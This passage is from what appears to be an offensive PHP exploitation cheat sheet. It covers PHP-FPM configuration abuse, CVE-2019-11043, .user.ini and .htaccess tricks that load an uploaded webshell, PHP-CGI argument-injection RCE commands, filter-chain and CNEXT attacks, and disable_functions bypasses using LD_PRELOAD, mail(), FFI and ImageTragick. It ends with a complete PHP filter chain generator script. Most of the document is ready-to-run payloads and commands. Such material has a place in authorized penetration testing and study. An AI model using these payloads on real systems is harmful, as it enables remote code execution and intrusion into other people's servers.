```ini
sendmail_path = /bin/sh -c 'id > /tmp/out'
```

Enable code execution from the request body with `PHP_VALUE` above, have the PHP body call `mail('', '', '')` (or another allowed trigger), then read `/tmp/out`. This requires an available mail trigger and a working `sendmail_path` override. The BorelEnzo fork implements this variant and documents PHP 8 compatibility details for extension code.

CVE-2019-11043 (Nginx + PHP-FPM underflow):

```text
Preconditions: Nginx forwards a .php location to PHP-FPM; PATH_INFO is set from
$fastcgi_path_info; SCRIPT_FILENAME uses $document_root$fastcgi_script_name;
fastcgi_split_path_info uses a ^...$ regex; a newline in the URI can empty PATH_INFO;
no try_files/script-existence check blocks missing scripts; PHP 7+ (exploit technique).
```

```bash
go install github.com/neex/phuip-fpizdam@latest
phuip-fpizdam http://TARGET/index.php
# After success, only some workers may be infected; retry the tool's target URL:
curl 'http://TARGET/index.php?a=id'
```

Affected PHP-FPM was fixed in PHP 7.1.33, 7.2.24, and 7.3.11 (check distribution backports). Adding `try_files $uri =404` (or another existence check) before `fastcgi_pass` blocks the attack.

## .user.ini and .htaccess

When you can write into a web-served directory, per-directory configuration can turn a file-write/upload primitive into code execution.

### .user.ini (CGI/FastCGI)

PHP reads `.user.ini` files only under the CGI/FastCGI SAPI (not Apache `mod_php`). Scanning starts in the requested script's directory and walks up to `DOCUMENT_ROOT`; if the script is outside the document root, only its own directory is scanned. Only `INI_ALL`, `INI_PERDIR`, and `INI_USER` directives are recognized; system-only directives such as `disable_functions`, `allow_url_include`, `extension`, and `ffi.enable` are ignored.

Place `.user.ini` in the script directory (or an ancestor up to the document root) and point `auto_prepend_file` / `auto_append_file` (`INI_PERDIR`) at an uploaded/written PHP payload; the payload does not need a `.php` extension:

```ini
auto_prepend_file = /var/www/html/uploads/shell.jpg
auto_append_file = /var/www/html/uploads/shell.jpg
```

Upload `shell.jpg`:

```php
<?php system($_GET[0]); ?>
```

Then request any existing `.php` script in that directory or a subdirectory whose scan reaches the `.user.ini`:

```bash
curl 'http://TARGET/uploads/index.php?0=id'
```

Operational details:

```text
Default filename is controlled by user_ini.filename (default .user.ini); empty disables scanning.
user_ini.cache_ttl defaults to 300 seconds, so a newly written file may not apply immediately to existing workers.
The payload path must be readable by the PHP worker and allowed by open_basedir.
The target directory must contain (or its parent must contain) a PHP script that the web server will execute.
After clearing/changing .user.ini, wait for cache expiry or hit a fresh worker.
```

### .htaccess (Apache)

Apache honors `.htaccess` only when `AllowOverride` permits the needed directives (for example `FileInfo`/`Options`, or `All`); Nginx and IIS ignore it. `php_value`/`php_flag` require `mod_php` and cannot use `php_admin_value`/`php_admin_flag`; under proxy_fcgi, use handler/rewrite directives or `.user.ini`.

Map an uploaded image/text extension to the PHP handler:

```apache
AddType application/x-httpd-php .jpg .png .txt
AddHandler application/x-httpd-php .jpg
SetHandler application/x-httpd-php
```

Prepend an uploaded payload to existing PHP scripts:

```apache
php_value auto_prepend_file /var/www/www/uploads/shell.jpg
php_value auto_append_file /var/www/www/uploads/shell.jpg
```

Execute an uploaded script as CGI outside PHP when `mod_cgi` and `Options +ExecCGI` are allowed (useful when command functions are disabled):

```apache
Options +ExecCGI
AddHandler cgi-script .sh
```

```bash
cat > shell.sh <<'EOF'
#!/bin/sh
echo 'Content-Type: text/plain'
echo
id
EOF
```

Request `/uploads/shell.sh`. See [Upload](upload.md) for `.htaccess`, `.user.ini`, and IIS `web.config` handler-mapping variants.

## PHP-CGI Argument Injection

Bug class: user-controlled query string becomes command-line arguments to `php-cgi`. This is the Metasploit-style category you usually see as PHP CGI argument injection.

Relevant CVEs:

```text
CVE-2012-1823: classic PHP-CGI query-string argument injection.
CVE-2024-4577: Windows PHP-CGI best-fit character bypass, similar impact.
```

Quick checks:

```bash
curl -i 'http://TARGET/index.php?-s'
curl -i 'http://TARGET/index.php?%2ds'
curl -i 'http://TARGET/index.php?%ADs'
```

If vulnerable, source disclosure often works with `-s`. RCE shape is to enable URL includes and prepend PHP from request body:

```bash
curl 'http://TARGET/index.php?-d+allow_url_include=1+-d+auto_prepend_file=php://input&0=id' \
  --data '<?php system($_GET[0]); ?>'
```

Encoded hyphen variant:

```bash
curl 'http://TARGET/index.php?%2dd+allow_url_include=1+%2dd+auto_prepend_file=php://input&0=id' \
  --data '<?php system($_GET[0]); ?>'
```

CVE-2024-4577 Windows best-fit uses soft hyphen as `-` on affected locales:

```bash
curl 'http://TARGET/index.php?%ADd+allow_url_include=1+%ADd+auto_prepend_file=php://input&0=id' \
  --data '<?php system($_GET[0]); ?>'
```

Other useful flags:

```text
-s                              source highlight / disclosure
-n                              no php.ini
-d key=value                    override ini value
-d disable_functions=           try clearing disabled_functions if allowed
-d open_basedir=                try clearing open_basedir if allowed
-d auto_prepend_file=php://input
-d auto_append_file=php://input
```

Notes:

```text
Works against CGI/FastCGI-style exposure, not normal mod_php.
CVE-2024-4577 is Windows/locale/codepage specific.
If `?` arguments are normalized by a proxy, try encoded hyphen and plus/space variants.
```

## PHP Filter / iconv CNEXT

Bug class: PHP file-read/LFI primitive plus `php://filter` can become RCE through filter-chain heap manipulation. The famous modern case is CVE-2024-2961, a glibc `iconv()` out-of-bounds write when converting to `ISO-2022-CN-EXT`.

Use when:

```text
You can read arbitrary files through php://filter.
Target is Linux/glibc, not Windows.
glibc is vulnerable or unpatched.
The app runs PHP and exposes a stable file read endpoint.
```

Triage payloads:

```text
/?file=php://filter/convert.base64-encode/resource=/etc/passwd
/?file=php://filter/convert.iconv.UTF-8.ISO-2022-CN-EXT/resource=/etc/passwd
/?file=php://filter/convert.iconv.UTF8.CSISO2022KR/resource=/etc/passwd
```

If the read endpoint supports filters and the target looks vulnerable, use a maintained exploit generator instead of hand-writing the chain:

```bash
git clone --recurse-submodules https://github.com/ambionics/cnext-exploits.git
```

Related filter-chain tools/ideas:

```text
php_filter_chain_generator: build PHP code through filters for include sinks.
wrapwrap: force prefix/suffix around filter output to satisfy parsers.
CNEXT / CVE-2024-2961: turn certain PHP file-read primitives into RCE.
```

Tool links and usage:

```bash
# CNEXT exploits
git clone --recurse-submodules https://github.com/ambionics/cnext-exploits.git
cd cnext-exploits
python3 -m pip install -r requirements.txt

# PHP filter chain generator
git clone https://github.com/synacktiv/php_filter_chain_generator
cd php_filter_chain_generator
python3 php_filter_chain_generator.py --chain '<?=`$_GET[0]`;?>'

# wrapwrap
git clone https://github.com/ambionics/wrapwrap
cd wrapwrap
python3 wrapwrap.py --help
```

Important distinction:

```text
filter-chain generator needs an include/eval-like sink.
CNEXT targets some read-only file disclosure primitives and may upgrade them to RCE.
pearcmd/peclcmd needs includable PEAR PHP files and argv-style query parsing.
PHP-CGI arg injection does not need LFI; it targets CGI argument parsing.
```

## Disabled Function Bypasses

`disable_functions` is an `INI_SYSTEM` directive: it removes named internal functions at PHP startup and cannot be restored with `ini_set()`, `.user.ini`, or `.htaccess`. FPM `PHP_VALUE`/`PHP_ADMIN_VALUE` can make `phpinfo()` display an empty list while previously removed functions stay uncallable, so verify with `function_exists()` and an actual call rather than trusting the output.

Quick triage:

```php
<?php
echo ini_get('disable_functions'), "\n";
foreach (['system','exec','shell_exec','passthru','popen','proc_open','pcntl_exec','mail','mb_send_mail','putenv','dl','error_log','file_put_contents'] as $f) {
    printf("%-16s %s\n", $f, function_exists($f) ? 'yes' : 'no');
}
echo 'pcntl=', (int)extension_loaded('pcntl'),
     ' ffi=', (int)extension_loaded('ffi'),
     ' imagick=', (int)extension_loaded('imagick'), "\n";
?>
```

Automatic discovery tools:

```text
https://github.com/teambi0s/dfunc-bypasser
https://github.com/l3m0n/Bypass_Disable_functions_Shell
https://github.com/carlospolop/phpwebshelllimited
```

### Remaining Command Functions

Check every alternative before trying complex chains:

```text
system        passthru        shell_exec      exec
popen         proc_open       backticks ``    pcntl_exec
```

```php
<?php
echo shell_exec('id');
echo `id`;                       // backticks use the same mechanism as shell_exec
echo system('id');
passthru('id');
exec('id', $out); print_r($out);
echo fread(popen('id', 'r'), 4096);
$p = []; proc_open('id', [1 => ['pipe', 'w']], $p);
echo isset($p[1]) ? stream_get_contents($p[1]) : '';
?>
```

`pcntl_exec()` is Unix-only, needs the `pcntl` extension loaded, and works only if `pcntl_exec` itself is not disabled. It takes the program path plus an **array** of arguments and replaces the current PHP worker process, so output goes to the worker's stdout/stderr rather than returning to PHP:

```php
<?php
if (function_exists('pcntl_exec')) {
    pcntl_exec('/bin/sh', ['-c', 'id > /tmp/pcntl.out']);
}
?>
```

Legacy/removed sinks are not modern bypasses: `preg_replace` `/e` was removed in PHP 7.0, string `assert()` in PHP 8.0, and `create_function()` in PHP 8.0. `dl()` is only available in CLI/embed SAPIs and CGI when invoked from the command line, so it is not a general web exploit; see the [dl() notes](https://www.php.net/manual/en/function.dl.php) if `phpinfo()` claims it exists.

### LD_PRELOAD + mail() (Chankro)

If `putenv()` and a function that launches a child binary are available, setting `LD_PRELOAD` to an attacker-controlled shared object can run code inside that child process, outside PHP's function blocklist. Functions known to spawn binaries on some configurations include `mail()`, `mb_send_mail()`, `imap_mail()`, `libvirt_connect()`, `gnupg_init()`, and `new Imagick()` on certain builds. Requirements:

```text
putenv + the triggering function are not disabled
child binary is dynamically linked and does not strip LD_PRELOAD
setuid binaries ignore LD_PRELOAD
shared object matches target arch/libc and PHP build
mail() / sendmail is configured and working
```

Example shared object (constructor runs when the child process loads it; unset `LD_PRELOAD` to avoid recursion in the child):

```c
#define _GNU_SOURCE
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor)) static void init(void) {
    unsetenv("LD_PRELOAD");
    system("/bin/sh -c 'id > /tmp/preload.out'");
}
```

```bash
gcc -shared -fPIC -o /tmp/evil.so evil.c
```

Chankro automates writing the `.so`, uploading it, setting `LD_PRELOAD`, and triggering the chain through `mail()` (falls back to `mb_send_mail` if mail is disabled but mbstring is present). It requires Python 2 syntax as documented by the project; `--path` is the absolute directory where the `.so` is dropped:

```bash
git clone https://github.com/TarlogicSecurity/Chankro.git
cd Chankro
cat > shell.sh <<'EOF'
#!/bin/sh
id > /tmp/chankro_shell.out
EOF
python2 chankro.py --arch 64 --input shell.sh --path /tmp --output bicho.php
```

### mail() Option Injection

`mail()` passes the fifth argument (`$additional_params`) to sendmail as extra command-line options. With some sendmail wrappers, options such as `-H "exec ..."` can execute a script even when `putenv` or `LD_PRELOAD` is unavailable:

```php
<?php
file_put_contents('/tmp/r.sh', "#!/bin/sh\nid > /tmp/mail.out\n");
chmod('/tmp/r.sh', 0777);
mail('a@b.c', 's', 'm', '', '-H "exec /tmp/r.sh"');
echo @file_get_contents('/tmp/mail.out');
?>
```

Requires `mail()` enabled and a sendmail binary/wrapper that accepts those flags; behavior varies by MTA and `sendmail_path`. If FPM is exposed, `PHP_ADMIN_VALUE sendmail_path=...` is the more reliable variant (see [PHP-FPM / FastCGI](#php-fpm--fastcgi)).

### FFI

With `ffi.enable=true` (or an exposed preloaded FFI scope), PHP's FFI extension can call native libc functions directly, bypassing `disable_functions` because no disabled PHP function is invoked:

```php
<?php
$ffi = FFI::cdef("int system(const char *command);", "libc.so.6");
$ffi->system('id > /tmp/ffi.out');
echo file_get_contents('/tmp/ffi.out');
?>
```

`ffi.enable` defaults to `"preload"` and is `INI_SYSTEM`. In `"preload"` mode, `FFI::cdef()` is only available in preloaded files, so web requests normally cannot call it; the dangerous prerequisites are `ffi.enable=true` or an application that exposes a preloaded FFI scope/object. The `FFI` class restriction does not apply to methods on overloaded `FFI\CData` objects.

### Imagick / ImageMagick (ImageTragick)

ImageMagick delegates can invoke commands or read/write files outside PHP's restrictions. CVE-2016-3714 (ImageTragick) affects ImageMagick before 6.9.3-10 and early 7.x before 7.0.1-1; the historical "Imagick <= 3.3.0" label refers to an old PoC, not an exact guarantee. Actual reachability depends on the ImageMagick backend, compiled delegates, and `policy.xml`.

Triage:

```php
<?php
if (class_exists('Imagick')) {
    print_r(Imagick::getVersion());
}
?>
```

```bash
convert -version
convert -list policy
```

MVG payload (`exploit.mvg`) targeting the vulnerable delegate:

```text
push graphic-context
viewbox 0 0 640 480
fill 'url(https://example.com/x.jpg"|id > /tmp/imagick.out")'
pop graphic-context
```

```php
<?php
$img = new Imagick();
$img->readImage('exploit.mvg');
?>
```

Modern ImageMagick installations ship hardening policies that deny `MVG`, `MSL`, `URL`, `VIDEO`, `PS`, `TEXT`, and delegate coders. Check `policy.xml` before assuming this works. Other old, version-specific bypasses (PHP 5.x Shellshock/CGI, early ionCube, Win32std, Perl `safe_mode`, PHP 7.0-8.0 filter bypasses in mm0r1's collection) require the exact PHP SAPI/version/module and should be verified rather than assumed.

### File-Write and Log Fallbacks

When no command function remains, pivot through file-write primitives and [Upload](upload.md) techniques:

```text
.user.ini / .htaccess handler mapping           -> see above and upload.md
User-Agent / access-log poisoning + LFI          -> see lfi.md
session.save_path poisoning + LFI                -> see lfi.md
error_log('<?php ... ?>', 3, '/var/www/html/s.php')
mail() to local MDA (PHP body in mail spool) + LFI
cron.d / authorized_keys / user startup files    -> once writable paths are found
```

`error_log()` with message type `3` appends to an arbitrary destination path when `error_log` is not disabled and the PHP worker can write there.

## open_basedir Bypasses and Notes

`open_basedir` restricts PHP filesystem operations to configured directory trees. It is an extra safeguard, not an OS sandbox; it can be tightened at runtime (e.g. to a subdirectory) but cannot normally be loosened when locked by php.ini/FPM. Read the current value from `phpinfo()` or `ini_get('open_basedir')`.

### Runtime Relative-Path Bypass (PHP <= 8.2)

With arbitrary PHP execution on Unix, a writable directory inside the allowed tree, and usable `chdir()`/`ini_set()`, PHP <= 8.2 may accept a relative `open_basedir` entry that validates inside the tree but resolves outside after changing directory. PHP 8.3 rejects `..` components in runtime `open_basedir` changes:

```php
<?php
$base = ini_get('open_basedir');
$here = getcwd();
mkdir('a/b/c', 0777, true);
chdir('a/b/c');
$old = ini_set('open_basedir', $base . PATH_SEPARATOR . './../../../');
chdir($here);
if ($old !== false) {
    var_dump(@file_get_contents('/etc/passwd'));
}
?>
```

### Unix Sockets Outside open_basedir

`open_basedir` does not restrict Unix-domain socket connections. If `stream_socket_client()` is callable and the PHP process has OS permission, it can talk to sockets outside the allowed tree (e.g. PHP-FPM, Docker, database sockets):

```php
<?php
$s = stream_socket_client('unix:///run/php/php-fpm.sock', $errno, $errstr, 3);
if ($s) {
    fwrite($s, base64_decode('<base64-encoded FastCGI records>'));
    echo stream_get_contents($s);
    fclose($s);
}
?>
```

See [SSRF](ssrf.md) for reaching sockets/listeners through other primitives and [PHP-FPM / FastCGI](#php-fpm--fastcgi) for the FastCGI record workflow.

### glob:// Directory Listing

`DirectoryIterator('glob://...')` with `?` wildcards can sometimes list directory entries outside `open_basedir`, but it lists names only; it does not read file contents:

```php
<?php
foreach (new DirectoryIterator('glob:///v??/run/*') as $f) {
    echo $f->__toString(), "\n";
}
?>
```

### Full Bypass via FastCGI

If a PHP-FPM socket or listener is reachable, a raw FastCGI request with `PHP_VALUE` setting `open_basedir=/`, `allow_url_include=On`, and `auto_prepend_file=php://input` overrides the pool's restriction for that request/worker; see [PHP-FPM / FastCGI](#php-fpm--fastcgi).

## Filter Chain Generator

```python
#!/usr/bin/env python3
import argparse
import base64
import re

# - Useful infos -
# https://book.hacktricks.xyz/pentesting-web/file-inclusion/lfi2rce-via-php-filters
# https://github.com/wupco/PHP_INCLUDE_TO_SHELL_CHAR_DICT
# https://gist.github.com/loknop/b27422d355ea1fd0d90d6dbc1e278d4d

# No need to guess a valid filename anymore
file_to_use = "php://temp"

conversions = {
    '0': 'convert.iconv.UTF8.UTF16LE|convert.iconv.UTF8.CSISO2022KR|convert.iconv.UCS2.UTF8|convert.iconv.8859_3.UCS2',
    '1': 'convert.iconv.ISO88597.UTF16|convert.iconv.RK1048.UCS-4LE|convert.iconv.UTF32.CP1167|convert.iconv.CP9066.CSUCS4',
    '2': 'convert.iconv.L5.UTF-32|convert.iconv.ISO88594.GB13000|convert.iconv.CP949.UTF32BE|convert.iconv.ISO_69372.CSIBM921',
    '3': 'convert.iconv.L6.UNICODE|convert.iconv.CP1282.ISO-IR-90|convert.iconv.ISO6937.8859_4|convert.iconv.IBM868.UTF-16LE',
    '4': 'convert.iconv.CP866.CSUNICODE|convert.iconv.CSISOLATIN5.ISO_6937-2|convert.iconv.CP950.UTF-16BE',
    '5': 'convert.iconv.UTF8.UTF16LE|convert.iconv.UTF8.CSISO2022KR|convert.iconv.UTF16.EUCTW|convert.iconv.8859_3.UCS2',
    '6': 'convert.iconv.INIS.UTF16|convert.iconv.CSIBM1133.IBM943|convert.iconv.CSIBM943.UCS4|convert.iconv.IBM866.UCS-2',
    '7': 'convert.iconv.851.UTF-16|convert.iconv.L1.T.618BIT|convert.iconv.ISO-IR-103.850|convert.iconv.PT154.UCS4',
    '8': 'convert.iconv.ISO2022KR.UTF16|convert.iconv.L6.UCS2',
    '9': 'convert.iconv.CSIBM1161.UNICODE|convert.iconv.ISO-IR-156.JOHAB',
    'A': 'convert.iconv.8859_3.UTF16|convert.iconv.863.SHIFT_JISX0213',
    'a': 'convert.iconv.CP1046.UTF32|convert.iconv.L6.UCS-2|convert.iconv.UTF-16LE.T.61-8BIT|convert.iconv.865.UCS-4LE',
    'B': 'convert.iconv.CP861.UTF-16|convert.iconv.L4.GB13000',
    'b': 'convert.iconv.JS.UNICODE|convert.iconv.L4.UCS2|convert.iconv.UCS-2.OSF00030010|convert.iconv.CSIBM1008.UTF32BE',
    'C': 'convert.iconv.UTF8.CSISO2022KR',
    'c': 'convert.iconv.L4.UTF32|convert.iconv.CP1250.UCS-2',
    'D': 'convert.iconv.INIS.UTF16|convert.iconv.CSIBM1133.IBM943|convert.iconv.IBM932.SHIFT_JISX0213',
    'd': 'convert.iconv.INIS.UTF16|convert.iconv.CSIBM1133.IBM943|convert.iconv.GBK.BIG5',
    'E': 'convert.iconv.IBM860.UTF16|convert.iconv.ISO-IR-143.ISO2022CNEXT',
    'e': 'convert.iconv.JS.UNICODE|convert.iconv.L4.UCS2|convert.iconv.UTF16.EUC-JP-MS|convert.iconv.ISO-8859-1.ISO_6937',
    'F': 'convert.iconv.L5.UTF-32|convert.iconv.ISO88594.GB13000|convert.iconv.CP950.SHIFT_JISX0213|convert.iconv.UHC.JOHAB',
    'f': 'convert.iconv.CP367.UTF-16|convert.iconv.CSIBM901.SHIFT_JISX0213',
    'g': 'convert.iconv.SE2.UTF-16|convert.iconv.CSIBM921.NAPLPS|convert.iconv.855.CP936|convert.iconv.IBM-932.UTF-8',
    'G': 'convert.iconv.L6.UNICODE|convert.iconv.CP1282.ISO-IR-90',
    'H': 'convert.iconv.CP1046.UTF16|convert.iconv.ISO6937.SHIFT_JISX0213',
    'h': 'convert.iconv.CSGB2312.UTF-32|convert.iconv.IBM-1161.IBM932|convert.iconv.GB13000.UTF16BE|convert.iconv.864.UTF-32LE',
    'I': 'convert.iconv.L5.UTF-32|convert.iconv.ISO88594.GB13000|convert.iconv.BIG5.SHIFT_JISX0213',
    'i': 'convert.iconv.DEC.UTF-16|convert.iconv.ISO8859-9.ISO_6937-2|convert.iconv.UTF16.GB13000',
    'J': 'convert.iconv.863.UNICODE|convert.iconv.ISIRI3342.UCS4',
    'j': 'convert.iconv.CP861.UTF-16|convert.iconv.L4.GB13000|convert.iconv.BIG5.JOHAB|convert.iconv.CP950.UTF16',
    'K': 'convert.iconv.863.UTF-16|convert.iconv.ISO6937.UTF16LE',
    'k': 'convert.iconv.JS.UNICODE|convert.iconv.L4.UCS2',
    'L': 'convert.iconv.IBM869.UTF16|convert.iconv.L3.CSISO90|convert.iconv.R9.ISO6937|convert.iconv.OSF00010100.UHC',
    'l': 'convert.iconv.CP-AR.UTF16|convert.iconv.8859_4.BIG5HKSCS|convert.iconv.MSCP1361.UTF-32LE|convert.iconv.IBM932.UCS-2BE',
    'M':'convert.iconv.CP869.UTF-32|convert.iconv.MACUK.UCS4|convert.iconv.UTF16BE.866|convert.iconv.MACUKRAINIAN.WCHAR_T',
    'm':'convert.iconv.SE2.UTF-16|convert.iconv.CSIBM921.NAPLPS|convert.iconv.CP1163.CSA_T500|convert.iconv.UCS-2.MSCP949',
    'N': 'convert.iconv.CP869.UTF-32|convert.iconv.MACUK.UCS4',
    'n': 'convert.iconv.ISO88594.UTF16|convert.iconv.IBM5347.UCS4|convert.iconv.UTF32BE.MS936|convert.iconv.OSF00010004.T.61',
    'O': 'convert.iconv.CSA_T500.UTF-32|convert.iconv.CP857.ISO-2022-JP-3|convert.iconv.ISO2022JP2.CP775',
    'o': 'convert.iconv.JS.UNICODE|convert.iconv.L4.UCS2|convert.iconv.UCS-4LE.OSF05010001|convert.iconv.IBM912.UTF-16LE',
    'P': 'convert.iconv.SE2.UTF-16|convert.iconv.CSIBM1161.IBM-932|convert.iconv.MS932.MS936|convert.iconv.BIG5.JOHAB',
    'p': 'convert.iconv.IBM891.CSUNICODE|convert.iconv.ISO8859-14.ISO6937|convert.iconv.BIG-FIVE.UCS-4',
    'q': 'convert.iconv.SE2.UTF-16|convert.iconv.CSIBM1161.IBM-932|convert.iconv.GBK.CP932|convert.iconv.BIG5.UCS2',
    'Q': 'convert.iconv.L6.UNICODE|convert.iconv.CP1282.ISO-IR-90|convert.iconv.CSA_T500-1983.UCS-2BE|convert.iconv.MIK.UCS2',
    'R': 'convert.iconv.PT.UTF32|convert.iconv.KOI8-U.IBM-932|convert.iconv.SJIS.EUCJP-WIN|convert.iconv.L10.UCS4',
    'r': 'convert.iconv.IBM869.UTF16|convert.iconv.L3.CSISO90|convert.iconv.ISO-IR-99.UCS-2BE|convert.iconv.L4.OSF00010101',
    'S': 'convert.iconv.INIS.UTF16|convert.iconv.CSIBM1133.IBM943|convert.iconv.GBK.SJIS',
    's': 'convert.iconv.IBM869.UTF16|convert.iconv.L3.CSISO90',
    'T': 'convert.iconv.L6.UNICODE|convert.iconv.CP1282.ISO-IR-90|convert.iconv.CSA_T500.L4|convert.iconv.ISO_8859-2.ISO-IR-103',
    't': 'convert.iconv.864.UTF32|convert.iconv.IBM912.NAPLPS',
    'U': 'convert.iconv.INIS.UTF16|convert.iconv.CSIBM1133.IBM943',
    'u': 'convert.iconv.CP1162.UTF32|convert.iconv.L4.T.61',
    'V': 'convert.iconv.CP861.UTF-16|convert.iconv.L4.GB13000|convert.iconv.BIG5.JOHAB',
    'v': 'convert.iconv.UTF8.UTF16LE|convert.iconv.UTF8.CSISO2022KR|convert.iconv.UTF16.EUCTW|convert.iconv.ISO-8859-14.UCS2',
    'W': 'convert.iconv.SE2.UTF-16|convert.iconv.CSIBM1161.IBM-932|convert.iconv.MS932.MS936',
    'w': 'convert.iconv.MAC.UTF16|convert.iconv.L8.UTF16BE',
    'X': 'convert.iconv.PT.UTF32|convert.iconv.KOI8-U.IBM-932',
    'x': 'convert.iconv.CP-AR.UTF16|convert.iconv.8859_4.BIG5HKSCS',
    'Y': 'convert.iconv.CP367.UTF-16|convert.iconv.CSIBM901.SHIFT_JISX0213|convert.iconv.UHC.CP1361',
    'y': 'convert.iconv.851.UTF-16|convert.iconv.L1.T.618BIT',
    'Z': 'convert.iconv.SE2.UTF-16|convert.iconv.CSIBM1161.IBM-932|convert.iconv.BIG5HKSCS.UTF16',
    'z': 'convert.iconv.865.UTF16|convert.iconv.CP901.ISO6937',
    '/': 'convert.iconv.IBM869.UTF16|convert.iconv.L3.CSISO90|convert.iconv.UCS2.UTF-8|convert.iconv.CSISOLATIN6.UCS-4',
    '+': 'convert.iconv.UTF8.UTF16|convert.iconv.WINDOWS-1258.UTF32LE|convert.iconv.ISIRI3342.ISO-IR-157',
    '=': ''
}

def generate_filter_chain(chain, debug_base64 = False):

    encoded_chain = chain
    # generate some garbage base64
    filters = "convert.iconv.UTF8.CSISO2022KR|"
    filters += "convert.base64-encode|"
    # make sure to get rid of any equal signs in both the string we just generated and the rest of the file
    filters += "convert.iconv.UTF8.UTF7|"


    for c in encoded_chain[::-1]:
        filters += conversions[c] + "|"
        # decode and reencode to get rid of everything that isn't valid base64
        filters += "convert.base64-decode|"
        filters += "convert.base64-encode|"
        # get rid of equal signs
        filters += "convert.iconv.UTF8.UTF7|"
    if not debug_base64:
        # don't add the decode while debugging chains
        filters += "convert.base64-decode"

    final_payload = f"php://filter/{filters}/resource={file_to_use}"
    return final_payload

def main():

    # Parsing command line arguments
    parser = argparse.ArgumentParser(description="PHP filter chain generator.")

    parser.add_argument("--chain", help="Content you want to generate. (you will maybe need to pad with spaces for your payload to work)", required=False)
    parser.add_argument("--rawbase64", help="The base64 value you want to test, the chain will be printed as base64 by PHP, useful to debug.", required=False)
    args = parser.parse_args()
    if args.chain is not None:
        chain = args.chain.encode('utf-8')
        base64_value = base64.b64encode(chain).decode('utf-8').replace("=", "")
        chain = generate_filter_chain(base64_value)
        print("[+] The following gadget chain will generate the following code : {} (base64 value: {})".format(args.chain, base64_value))
        print(chain)
    if args.rawbase64 is not None:
        rawbase64 = args.rawbase64.replace("=", "")
        match = re.search("^([A-Za-z0-9+/])*$", rawbase64)
        if (match):
            chain = generate_filter_chain(rawbase64, True)
            print(chain)
        else:
            print ("[-] Base64 string required.")
            exit(1)

if __name__ == "__main__":
    main()
```
